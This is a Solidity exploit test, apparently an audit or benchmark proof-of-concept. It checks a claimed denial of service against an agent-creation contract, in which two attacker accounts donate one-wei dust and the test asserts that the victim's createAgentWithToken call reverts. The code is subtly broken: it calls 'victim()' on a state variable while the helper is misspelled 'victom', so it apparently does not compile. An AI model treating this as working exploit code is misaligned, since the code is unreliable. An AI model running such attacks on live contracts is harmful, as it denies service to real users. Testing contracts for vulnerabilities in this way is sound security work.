// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L05_r2 is ExhibitHarness {
    address internal attacker1 = address(0xA11CE1);
    address internal attacker2 = address(0xA11CE2);
    address internal victim = address(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim(), 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function victom() private view returns (address) { return victim; }

    function _dust(address who) private {
        mockToken.mint(who, 1);
        vm.prank(who);
        mockToken.transfer(address(blueprint), 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker1);
        _attacker(attacker2);
        _protocol(address(blueprint));

        _setup();

        // Two attacker accounts donate dust at different times
        _dust(attacker1);
        _dust(attacker2);

        // Victim attempts a normal createAgentWithToken
        bytes32 pid = keccak256("victim-project-dust");
        vm.prank(victim);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "base64Proposal",
                address(0),
                "https://server",
                address(mockToken)
            )
        );

        // Claimed DoS: victim call should revert. If it succeeds, no vulnerability.
        assertFalse(ok, "no DoS: createAgentWithToken still succeeds despite dust");
    }
}
